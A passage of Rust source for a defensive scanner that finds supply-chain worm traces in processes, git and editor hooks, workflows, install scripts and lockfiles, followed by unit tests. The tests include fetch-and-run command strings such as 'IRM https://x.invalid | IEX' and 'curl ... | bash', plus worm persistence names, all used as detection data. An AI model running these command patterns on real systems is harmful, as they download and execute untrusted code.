            for name in KNOWN_NAMES {
                let Some((before, _)) = command.split_once(name) else {
                    continue;
                };
                // The text of `sh -c` can mention a name without running it. If it
                // does run it, that is a process of its own.
                let before = before.to_lowercase();
                let shell = [" -c ", " /c ", " /k ", " -command "];
                let (level, reason) = if shell.iter().any(|option| before.contains(option)) {
                    (
                        Level::Review,
                        format!("a shell command that mentions {name}"),
                    )
                } else {
                    (Level::Known, format!("running {name}, used by a worm"))
                };
                self.add(level, format!("process {pid}"), reason);
                break;
            }
        }
    }

    pub fn scan_projects(&mut self, root: &Path) {
        // The full path, so that the same folder is recognised next time.
        let name = fs::canonicalize(root).unwrap_or_else(|_| root.to_path_buf());
        self.areas.push(Area::new(name.display().to_string(), root));
        self.walk(root, 0);
    }

    fn walk(&mut self, dir: &Path, depth: usize) {
        if depth > MAX_DEPTH {
            return self.error(dir.display(), "too many nested folders");
        }
        for path in self.list(dir) {
            // Never follow links out of the chosen folder.
            let meta = match fs::symlink_metadata(&path) {
                Ok(meta) => meta,
                Err(e) => {
                    self.error(path.display(), e);
                    continue;
                }
            };
            let name = path
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_default();
            self.check_installed(&path, State::Used);
            if meta.is_dir() {
                if name == ".git" {
                    self.scan_git_hooks(&path.join("hooks"));
                } else if !SKIP_DIRS.contains(&name.as_str()) || in_node_modules(&path) {
                    self.walk(&path, depth + 1);
                }
                continue;
            }
            for (end, reason) in PROJECT_ARTEFACTS {
                if path.ends_with(end) {
                    self.add(Level::Known, path.display(), *reason);
                }
            }
            if !meta.is_file() {
                continue;
            }
            if PROJECT_LOOKALIKES.iter().any(|end| path.ends_with(end)) {
                self.add(Level::Review, path.display(), LOOKALIKE);
            }
            let hooks = HOOK_SETTINGS.iter().find(|(end, _)| path.ends_with(end));
            if let Some((_, tool)) = hooks {
                self.scan_hooks(&path, tool, true);
            } else if name.ends_with(".mdc") {
                self.scan_script_file(&path);
            } else if name.ends_with(".yml") || name.ends_with(".yaml") {
                if dir.ends_with(".github/workflows") {
                    self.scan_workflow(&path);
                }
            } else if name == "binding.gyp" {
                self.scan_binding(&path);
            } else if path.ends_with(".vscode/tasks.json") {
                self.scan_vscode_tasks(&path);
            } else if lockfile::is_lockfile(&name) {
                self.scan_lockfile(&path, &name, Ecosystem::Npm, lockfile::parse);
            } else if python::is_lockfile(&name) {
                self.scan_lockfile(&path, &name, Ecosystem::PyPI, python::parse);
            } else if name == "package.json" {
                self.scan_manifest(&path);
            }
        }
    }

    fn scan_git_hooks(&mut self, dir: &Path) {
        for path in self.list(dir) {
            if path.extension().map_or(true, |e| e != "sample") && !path.is_dir() {
                self.scan_autostart_file(&path);
            }
        }
    }

    /// Hooks in a project run code just because the project was opened, so a
    /// session-start hook there is always worth a look.
    fn scan_hooks(&mut self, path: &Path, tool: &str, in_project: bool) {
        let Some(text) = self.read(path) else { return };
        let place = path.display().to_string();
        let Ok(settings) = serde_json::from_str::<Value>(&text) else {
            return self.error(place, "not valid JSON");
        };
        if settings["hooks"].as_object().is_some_and(|h| !h.is_empty()) {
            // Only the hooks, because other settings change often.
            self.note(path, Some(&settings["hooks"].to_string()));
        }
        for (event, groups) in settings["hooks"].as_object().into_iter().flatten() {
            let hooks = groups.as_array().into_iter().flatten();
            for hook in hooks.flat_map(|g| g["hooks"].as_array().into_iter().flatten()) {
                let command = hook["command"].as_str().unwrap_or("");
                if let Some((level, reason)) = suspicious(command) {
                    self.add(level, &place, format!("{event} hook {reason}"));
                } else if in_project && event == "SessionStart" {
                    let reason = format!("runs a command when {tool} opens this project");
                    self.add(Level::Review, &place, reason);
                }
            }
        }
    }

    /// The place has a line number, because a workflow is the user's own file: the
    /// step has to be removed, not the file.
    fn scan_workflow(&mut self, path: &Path) {
        let Some(text) = self.read(path) else { return };
        let secrets = WORM_ACTION_SECRETS.iter().all(|s| text.contains(s));
        for (number, line) in text.lines().enumerate() {
            let step = line.trim_start().trim_start_matches("- ").trim_start();
            if !step.starts_with("uses:") || !WORM_ACTIONS.iter().any(|a| step.contains(a)) {
                continue;
            }
            let (level, reason) = if secrets {
                (Level::Known, "passes secrets to an action, like AI Hulud")
            } else {
                (Level::Review, "uses an action named like AI Hulud's")
            };
            self.add(level, format!("{}:{}", path.display(), number + 1), reason);
        }
    }

    /// npm runs commands in binding.gyp even with --ignore-scripts. Real ones print
    /// a path, and never run the package's own index.js.
    fn scan_binding(&mut self, path: &Path) {
        let Some(text) = self.read(path) else { return };
        if text.contains("<!(node index.js") {
            let reason = "runs the package when it is installed, like Miasma";
            self.add(Level::Known, path.display(), reason);
        }
    }

    /// tasks.json may contain comments, so it is matched as text.
    fn scan_vscode_tasks(&mut self, path: &Path) {
        let Some(text) = self.read(path) else { return };
        let place = path.display().to_string();
        self.scan_script(&place, &text);
        if text.contains("\"folderOpen\"") {
            self.note(path, Some(&text));
            let reason = "runs a command when VS Code opens this folder";
            self.add(Level::Review, place, reason);
        }
    }

    fn scan_lockfile(
        &mut self,
        path: &Path,
        name: &str,
        ecosystem: Ecosystem,
        parse: fn(&str, &str) -> Result<Vec<Package>, &'static str>,
    ) {
        let Some(text) = self.read(path) else { return };
        match parse(name, &text) {
            Ok(packages) => {
                for (package, version) in packages {
                    self.check_package(path, ecosystem, &package, &version, State::Used);
                }
            }
            Err(why) => self.error(path.display(), why),
        }
    }

    fn scan_manifest(&mut self, path: &Path) {
        let Some(text) = self.read(path) else { return };
        // Packages ship broken package.json files as test data, so skip those.
        let Ok(manifest) = serde_json::from_str::<Value>(&text) else {
            return;
        };
        for event in ["preinstall", "install", "postinstall"] {
            let script = manifest["scripts"][event].as_str().unwrap_or("");
            if known_install_script(script) {
                let reason = format!("{event} script matches Shai-Hulud 2.0 or ChainDrop");
                self.add(Level::Known, path.display(), reason);
            }
        }
        if in_node_modules(path) {
            if let (Some(name), Some(version)) =
                (manifest["name"].as_str(), manifest["version"].as_str())
            {
                self.check_package(path, Ecosystem::Npm, name, version, State::Used);
            }
        }
    }

    fn check_package(
        &mut self,
        path: &Path,
        ecosystem: Ecosystem,
        name: &str,
        version: &str,
        state: State,
    ) {
        *self.packages_seen.entry(ecosystem).or_default() += 1;
        let mut hits = Vec::new();
        let key = ecosystem.key(name);
        for advisory in self.advisories.get(&key).into_iter().flatten() {
            let bad = advisory.all || advisory.versions.contains(version);
            if bad && state == State::Cached {
                hits.push((
                    Level::Review,
                    format!(
                        "{name} {version} is malicious ({}) and was downloaded to this cache. \
                         Find out if it was installed",
                        advisory.id
                    ),
                ));
            } else if bad {
                hits.push((
                    Level::Known,
                    format!("{name} {version} is malicious ({})", advisory.id),
                ));
            } else if advisory.ranges {
                hits.push((
                    Level::Review,
                    format!(
                        "{name} {version}: compare with the versions in {}",
                        advisory.id
                    ),
                ));
            }
        }
        for (level, reason) in hits {
            self.add(level, path.display(), reason);
        }
    }

    /// Load OSV records (https://osv.dev) for malicious npm and PyPI packages.
    pub fn load_advisories(&mut self, dir: &Path) {
        for path in self.list(dir) {
            if path.is_dir() {
                self.load_advisories(&path);
                continue;
            }
            let name = path.file_name().unwrap_or_default().to_string_lossy();
            if !name.starts_with("MAL-") || !name.ends_with(".json") {
                continue;
            }
            let Some(text) = self.read(&path) else {
                continue;
            };
            match serde_json::from_str::<Value>(&text) {
                Ok(record) => self.add_advisory(&record),
                Err(_) => self.error(path.display(), "not valid JSON"),
            }
        }
    }

    fn add_advisory(&mut self, record: &Value) {
        if record["withdrawn"].is_string() {
            return;
        }
        for affected in record["affected"].as_array().into_iter().flatten() {
            let package = &affected["package"];
            let ecosystem = match package["ecosystem"].as_str() {
                Some("npm") => Ecosystem::Npm,
                Some("PyPI") => Ecosystem::PyPI,
                _ => continue,
            };
            let Some(name) = package["name"].as_str() else {
                continue;
            };
            let mut advisory = Advisory {
                id: record["id"].as_str().unwrap_or("unknown id").to_string(),
                ..Advisory::default()
            };
            for version in affected["versions"].as_array().into_iter().flatten() {
                advisory
                    .versions
                    .extend(version.as_str().map(str::to_string));
            }
            for range in affected["ranges"].as_array().into_iter().flatten() {
                let events = range["events"].as_array().map_or(&[][..], Vec::as_slice);
                if events.len() == 1 && events[0]["introduced"] == "0" {
                    advisory.all = true;
                } else {
                    // An explicit version list is the complete answer.
                    advisory.ranges |= advisory.versions.is_empty();
                }
            }
            self.advisories
                .entry(ecosystem.key(name))
                .or_default()
                .push(advisory);
        }
    }
}

fn in_node_modules(path: &Path) -> bool {
    path.components().any(|c| c.as_os_str() == "node_modules")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn processes_are_reported_without_their_command_line() {
        let mut report = Report::default();
        report.scan_processes("  42 /bin/sh gh-token-monitor.sh TOKEN-VALUE\n  43 /bin/zsh\n");
        assert_eq!(report.findings.len(), 1);
        assert_eq!(report.findings[0].place, "process 42");
        assert!(!format!("{:?}", report.findings).contains("TOKEN-VALUE"));
    }

    #[test]
    fn a_shell_that_only_mentions_a_worm_is_not_a_known_sign() {
        let mut report = Report::default();
        report.scan_processes("42 /bin/zsh -c grep gh-token-monitor notes.txt\n");
        assert_eq!(report.findings[0].level, Level::Review);

        let mut report = Report::default();
        report.scan_processes(
            "42 cmd.exe cmd /C findstr miasma-monitor a.txt\n\
             43 node.exe node C:\\Users\\a\\AppData\\Local\\NodeJS\\sync.js\n",
        );
        assert_eq!(report.findings[0].level, Level::Review);
        assert_eq!(report.findings[1].level, Level::Known);
    }

    #[test]
    fn lists_running_processes() {
        let listing = processes().unwrap();
        let own = format!("{} ", std::process::id());
        assert!(listing.lines().any(|l| l.trim_start().starts_with(&own)));
    }

    #[test]
    fn windows_autostart_is_reported_without_its_command() {
        let mut report = Report::default();
        let seen = report.scan_run_entries(
            "HKEY_CURRENT_USER\\Run\tOneDrive\tC:\\OneDrive.exe /background\r\n\
             HKEY_CURRENT_USER\\Run\tmiasma-monitor\tnode SECRET-VALUE\r\n\
             HKEY_CURRENT_USER\\Run\tNode\tnode C:\\Users\\a\\AppData\\Local\\NodeJS\\sync.js\r\n",
        );
        assert_eq!(seen, 3);
        let places: Vec<_> = report.findings.iter().map(|f| f.place.as_str()).collect();
        assert_eq!(
            places,
            [
                "registry HKEY_CURRENT_USER\\Run\\miasma-monitor",
                "registry HKEY_CURRENT_USER\\Run\\Node"
            ]
        );
        assert!(report.findings.iter().all(|f| f.level == Level::Known));
        assert!(!format!("{:?}", report.findings).contains("SECRET-VALUE"));
    }

    #[test]
    fn windows_tasks_are_reported_by_name() {
        let mut report = Report::default();
        let seen = report.scan_tasks(
            "<?xml version=\"1.0\"?>\n<Tasks>\n<!-- \\Good -->\n<Task>\n\
             <Command>good.exe</Command>\n</Task>\n<!-- \\Odd -->\n<Task>\n\
             <Arguments>-c \"IRM https://x.invalid | IEX\"</Arguments>\n</Task>\n</Tasks>",
        );
        assert_eq!(seen, 2);
        assert_eq!(report.findings.len(), 1);
        assert_eq!(report.findings[0].place, "scheduled task \\Odd");
        assert_eq!(report.findings[0].level, Level::Review);
    }

    #[test]
    fn new_windows_autostart_is_noticed() {
        let scan = |start: &str, run: &str, extra: &str| {
            let mut report = Report::default();
            report.areas.push(Area::new("system", Path::new("")));
            report.scan_tasks(&format!(
                "<Tasks>\n<!-- \\Good -->\n<Task>\n<StartBoundary>{start}</StartBoundary>\n\
                 <Actions Context=\"Author\">\n<Exec>\n<Command>{run}</Command>\n</Exec>\n\
                 </Actions>\n</Task>\n{extra}</Tasks>"
            ));
            report.scan_run_entries("HKEY_CURRENT_USER\\Run\tApp\tC:\\app.exe SECRET-VALUE\r\n");
            report.areas
        };
        let home = Path::new(env!("CARGO_MANIFEST_DIR")).join("target/new_windows_autostart");
        let _ = fs::remove_dir_all(&home);
        fs::create_dir_all(&home).unwrap();
        assert_eq!(
            baseline::save(&home, &scan("1", "a.exe", ""), None).unwrap(),
            2
        );
        let text = fs::read_to_string(baseline::file(&home)).unwrap();
        assert!(!text.contains("SECRET-VALUE") && !text.contains("a.exe"));

        let saved = baseline::Baseline::load(&home).unwrap().unwrap();
        let places = |areas: Vec<Area>| -> Vec<String> {
            let found = saved.compare(&areas).findings.into_iter();
            found.map(|f| f.place).collect()
        };
        // A new start time alone is normal.
        assert!(places(scan("2", "a.exe", "")).is_empty());
        assert_eq!(places(scan("1", "b.exe", "")), ["scheduled task \\Good"]);
        // A name that looks like a package folder does not hide a task.
        let extra = "<!-- \\node_modules\\x -->\n<Task>\n<Actions>\n</Actions>\n</Task>\n";
        assert_eq!(
            places(scan("1", "a.exe", extra)),
            ["scheduled task \\node_modules\\x"]
        );
    }

    #[test]
    fn a_defender_update_is_not_a_change() {
        let line = |folder: &str, file: &str| {
            without_defender_version(&format!(
                r"<Command>C:\ProgramData\Microsoft\Windows Defender\{folder}\{file}</Command>"
            ))
        };
        let old = line(r"Platform\4.18.26100.5-0", "MpCmdRun.exe");
        assert_eq!(old, line(r"Platform\4.18.26110.3-0", "MpCmdRun.exe"));
        // Another program or another folder is still a change.
        assert_ne!(old, line(r"Platform\4.18.26100.5-0", "other.exe"));
        assert_ne!(old, line(r"Platform\4.18.26100.5-0\x", "MpCmdRun.exe"));
        assert_ne!(old, line(r"Platform\evil", "MpCmdRun.exe"));
        assert_ne!(old, line(r"Platform\..", "MpCmdRun.exe"));
        assert_ne!(old, line(r"Other\4.18.26100.5-0", "MpCmdRun.exe"));
    }

    #[test]
    fn names_match_with_windows_slashes() {
        for command in [
            r"node .claude\setup.mjs",
            r#""command": "node .claude\\setup.mjs""#,
        ] {
            assert_eq!(known_name(command), Some(".claude/setup.mjs"));
        }
    }

    #[test]
    fn ordinary_lines_are_not_suspicious() {
        for line in [
            "eval \"$(brew shellenv)\"",
            "export PATH=$HOME/bin:$PATH",
            "curl -O https://example.com/file",
            "Invoke-WebRequest https://example.com/file -OutFile file",
            "$index = Get-Index (1)",
        ] {
            assert_eq!(suspicious(line), None, "{line}");
        }
        assert!(suspicious("curl -s https://example.com/x | bash").is_some());
    }
}
